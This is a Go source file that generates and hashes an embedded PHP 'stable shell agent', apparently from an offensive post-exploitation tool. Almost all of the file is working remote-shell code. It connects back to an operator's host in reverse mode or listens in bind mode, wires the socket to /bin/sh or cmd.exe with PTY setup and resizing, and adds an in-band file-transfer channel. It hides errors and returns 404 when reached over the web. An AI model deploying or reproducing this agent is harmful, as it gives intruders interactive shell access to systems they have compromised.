package generator

import (
	"crypto/sha256"
	"encoding/hex"
	"strings"
)

// StableAgent returns the PHP agent used by StabilizeSession. It is a
// tunnel.php-style CLI bridge: in --reverse mode it dials host:port, in --bind
// mode it listens on host:port, then bridges the socket to a local shell
// (script -qc /bin/sh on Unix for a PTY, cmd.exe on Windows). Optional
// --cols/--rows set the initial PTY size; after connecting, a NUL-framed
// control message (\x00LGSRESIZE:<cols>,<rows>\n) resizes the PTY in-band
// without reaching the shell's stdin.
//
// The agent reads all parameters from argv so the template embeds no target
// specific values. It uses non-blocking polling instead of stream_select so it
// works on Windows pipes as well.
func StableAgent() (code string, sha string, size int) {
	code = strings.Replace(stableAgentTemplate, "__LGS_FILE_HELPERS__", stableFileAgentPHP, 1)
	sum := sha256.Sum256([]byte(code))
	return code, hex.EncodeToString(sum[:]), len(code)
}

const stableAgentTemplate = `<?php
/* Logos stable shell agent (tunnel.php style)
 * Usage:
 *   php tunnel.php --reverse <lhost> <lport> [--cols 100 --rows 30]
 *   php tunnel.php --bind <bindHost> <port> [--cols 100 --rows 30]
 */
if (PHP_SAPI !== 'cli') { http_response_code(404); exit; }
@error_reporting(0);
@ini_set('display_errors', '0');
@set_time_limit(0);
__LGS_FILE_HELPERS__

function lgs_agent_find_pts($root) {
    $parent = array();
    foreach ((array)@glob('/proc/[0-9]*/stat') as $f) {
        $s = @file_get_contents($f);
        if ($s === false || $s === '') { continue; }
        $rp = strrpos($s, ')');
        if ($rp === false) { continue; }
        $rest = explode(' ', trim(substr($s, $rp + 1)));
        if (count($rest) < 2) { continue; }
        $parent[(int)basename(dirname($f))] = (int)$rest[1];
    }
    foreach ($parent as $pid => $ppid) {
        $p = $pid; $depth = 0; $ok = false;
        while ($p > 1 && $depth < 12) {
            if ($p === $root) { $ok = true; break; }
            if (!isset($parent[$p])) { break; }
            $p = $parent[$p]; $depth++;
        }
        if (!$ok) { continue; }
        $t = @readlink('/proc/' . $pid . '/fd/0');
        if (is_string($t) && strpos($t, '/dev/pts/') === 0) { return $t; }
    }
    return '';
}

$__mode = '';
$__host = '';
$__port = 0;
$__cols = 100;
$__rows = 30;
$__token = '';
$__args = isset($argv) ? $argv : array();
for ($i = 1; $i < count($__args); $i++) {
    if ($__args[$i] === '--reverse' || $__args[$i] === '--bind') {
        $__mode = substr($__args[$i], 2);
        if (isset($__args[$i + 1])) { $__host = (string)$__args[$i + 1]; }
        if (isset($__args[$i + 2])) { $__port = (int)$__args[$i + 2]; $i += 2; }
    } elseif ($__args[$i] === '--cols' && isset($__args[$i + 1])) {
        $__cols = (int)$__args[$i + 1]; $i++;
    } elseif ($__args[$i] === '--rows' && isset($__args[$i + 1])) {
        $__rows = (int)$__args[$i + 1]; $i++;
    } elseif ($__args[$i] === '--token' && isset($__args[$i + 1])) {
        $__token = (string)$__args[$i + 1]; $i++;
    }
}
if ($__cols < 20 || $__cols > 500) { $__cols = 100; }
if ($__rows < 5 || $__rows > 200) { $__rows = 30; }
if (($__mode !== 'reverse' && $__mode !== 'bind') || $__host === '' || $__port < 1 || $__port > 65535) { exit(2); }

$__sock = false;
$__srv = false;
$__en = 0;
$__es = '';
if ($__mode === 'reverse') {
    $__sock = @stream_socket_client('tcp://' . $__host . ':' . $__port, $__en, $__es, 10);
} else {
    $__srv = @stream_socket_server('tcp://' . $__host . ':' . $__port, $__en, $__es);
    if ($__srv) {
        @stream_set_timeout($__srv, 86400);
        $__sock = @stream_socket_accept($__srv, 86400);
    }
}
if (!$__sock) { if ($__srv) { @fclose($__srv); } exit(3); }
if ($__mode === 'bind' && $__token !== '') {
    @fwrite($__sock, "LGS_STABLE:" . $__token . "\n");
    @fflush($__sock);
}

$__inner = 'sh';
if (DIRECTORY_SEPARATOR === '\\') {
    $__inner = 'cmd.exe';
} else {
    $__script = trim((string)@shell_exec('command -v script 2>/dev/null'));
    if ($__script !== '') {
        $__shcmd = 'stty rows ' . $__rows . ' cols ' . $__cols . ' 2>/dev/null; exec /bin/sh';
        $__inner = 'TERM=xterm-256color ' . $__script . ' -qc ' . escapeshellarg($__shcmd) . ' /dev/null';
    } else {
        $__inner = 'TERM=xterm-256color /bin/sh';
    }
}

$__proc = false;
$__pipes = array();
$__winIO = (DIRECTORY_SEPARATOR === '\\');
$__outFile = '';
$__errFile = '';
$__outOff = 0;
$__errOff = 0;
if (function_exists('proc_open')) {
    if ($__winIO) {
        $__base = @tempnam(sys_get_temp_dir(), 'lgs_');
        if ($__base !== false) {
            $__outFile = $__base . '.out';
            $__errFile = $__base . '.err';
            @unlink($__base);
            @file_put_contents($__outFile, '');
            @file_put_contents($__errFile, '');
            $__spec = array(0 => array('pipe', 'r'), 1 => array('file', $__outFile, 'a'), 2 => array('file', $__errFile, 'a'));
            $__proc = @proc_open($__inner, $__spec, $__pipes);
        }
    } else {
        $__spec = array(0 => array('pipe', 'r'), 1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
        $__proc = @proc_open($__inner, $__spec, $__pipes);
    }
}
if (!is_resource($__proc)) {
    if ($__outFile !== '') { @unlink($__outFile); }
    if ($__errFile !== '') { @unlink($__errFile); }
    @fwrite($__sock, "Logos agent: proc_open failed\r\n");
    @fclose($__sock);
    if ($__srv) { @fclose($__srv); }
    exit(4);
}
if (isset($__pipes[0])) { @stream_set_blocking($__pipes[0], true); }
foreach (array(1, 2) as $__pi) { if (isset($__pipes[$__pi]) && is_resource($__pipes[$__pi])) { @stream_set_blocking($__pipes[$__pi], false); } }
@stream_set_blocking($__sock, true);
@stream_set_timeout($__sock, 0, 20000);

$__buf = '';
$__pts = '';
$__resize = function ($cols, $rows) use (&$__pts, $__proc) {
    if ($__pts === '') {
        $st = @proc_get_status($__proc);
        $pid = (is_array($st) && isset($st['pid'])) ? (int)$st['pid'] : 0;
        if ($pid > 0) { $__pts = lgs_agent_find_pts($pid); }
    }
    if ($__pts === '') { return; }
    $c = max(20, min(500, (int)$cols));
    $r = max(5, min(200, (int)$rows));
    @shell_exec('stty -F ' . escapeshellarg($__pts) . ' rows ' . $r . ' cols ' . $c . ' 2>/dev/null || stty rows ' . $r . ' cols ' . $c . ' < ' . escapeshellarg($__pts) . ' 2>/dev/null');
};
$__sockOpen = true;
while (true) {
    $__did = false;
    if ($__sockOpen) {
        $__in = @fread($__sock, 8192);
        if ($__in !== '' && $__in !== false) {
            $__buf .= $__in;
            while ($__buf !== '') {
                if ($__buf[0] === "\x00") {
                    $__magicR = "\x00LGSRESIZE:";
                    $__magicF = "\x00LGSFILE:";
                    $__len = strlen($__buf);
                    if ($__len < strlen($__magicR) && strncmp($__buf, $__magicR, $__len) === 0) { break; }
                    if ($__len < strlen($__magicF) && strncmp($__buf, $__magicF, $__len) === 0) { break; }
                    if (strncmp($__buf, $__magicR, strlen($__magicR)) === 0) {
                        $__pos = strpos($__buf, "\n");
                        if ($__pos === false) { break; }
                        $__line = substr($__buf, strlen($__magicR), $__pos - strlen($__magicR));
                        $__buf = substr($__buf, $__pos + 1);
                        $__parts = explode(',', $__line);
                        if (count($__parts) === 2) { $__resize((int)$__parts[0], (int)$__parts[1]); }
                        $__did = true;
                        continue;
                    }
                    if (strncmp($__buf, $__magicF, strlen($__magicF)) === 0) {
                        $__pos = strpos($__buf, "\n");
                        if ($__pos === false) { break; }
                        $__line = substr($__buf, strlen($__magicF), $__pos - strlen($__magicF));
                        $__buf = substr($__buf, $__pos + 1);
                        $__sep = strpos($__line, ':');
                        if ($__sep !== false) {
                            $__id = substr($__line, 0, $__sep);
                            $__pl = substr($__line, $__sep + 1);
                            $__resp = lgs_file_handle($__pl);
                            if ($__sockOpen) { lgs_fwrite_all($__sock, lgs_frame_resp($__id, $__resp)); }
                        }
                        $__did = true;
                        continue;
                    }
                    if (isset($__pipes[0]) && is_resource($__pipes[0])) { @fwrite($__pipes[0], "\x00"); }
                    $__buf = substr($__buf, 1);
                    $__did = true;
                    continue;
                }
                $__nul = strpos($__buf, "\x00");
                if ($__nul === false) {
                    if (isset($__pipes[0]) && is_resource($__pipes[0])) { @fwrite($__pipes[0], $__buf); }
                    $__buf = '';
                } elseif ($__nul > 0) {
                    if (isset($__pipes[0]) && is_resource($__pipes[0])) { @fwrite($__pipes[0], substr($__buf, 0, $__nul)); }
                    $__buf = substr($__buf, $__nul);
                }
                $__did = true;
            }
        } else {
            $__meta = @stream_get_meta_data($__sock);
            if (is_array($__meta) && !empty($__meta['eof'])) { $__sockOpen = false; }
        }
    }
    if ($__winIO) {
        $__out = lgs_read_file_append($__outFile, $__outOff, 8192);
        if ($__out !== '') {
            if ($__sockOpen) { lgs_fwrite_all($__sock, $__out); }
            $__did = true;
        }
        $__errOut = lgs_read_file_append($__errFile, $__errOff, 8192);
        if ($__errOut !== '') {
            if ($__sockOpen) { lgs_fwrite_all($__sock, $__errOut); }
            $__did = true;
        }
    } else {
        foreach (array(1, 2) as $__idx) {
            if (!isset($__pipes[$__idx]) || !is_resource($__pipes[$__idx])) { continue; }
            $__out = lgs_read_pipe($__pipes[$__idx], 8192);
            if ($__out !== '') {
                if ($__sockOpen) { lgs_fwrite_all($__sock, $__out); }
                $__did = true;
            }
        }
    }
    $__st = @proc_get_status($__proc);
    if (!is_array($__st) || empty($__st['running'])) { break; }
    if (!$__sockOpen) { break; }
    if (!$__did) { usleep(10000); }
}

@proc_terminate($__proc);
foreach ($__pipes as $__p) { if (is_resource($__p)) { @fclose($__p); } }
@proc_close($__proc);
if ($__outFile !== '') { @unlink($__outFile); }
if ($__errFile !== '') { @unlink($__errFile); }
if ($__sockOpen) { @fclose($__sock); }
if ($__srv) { @fclose($__srv); }
exit(0);
`
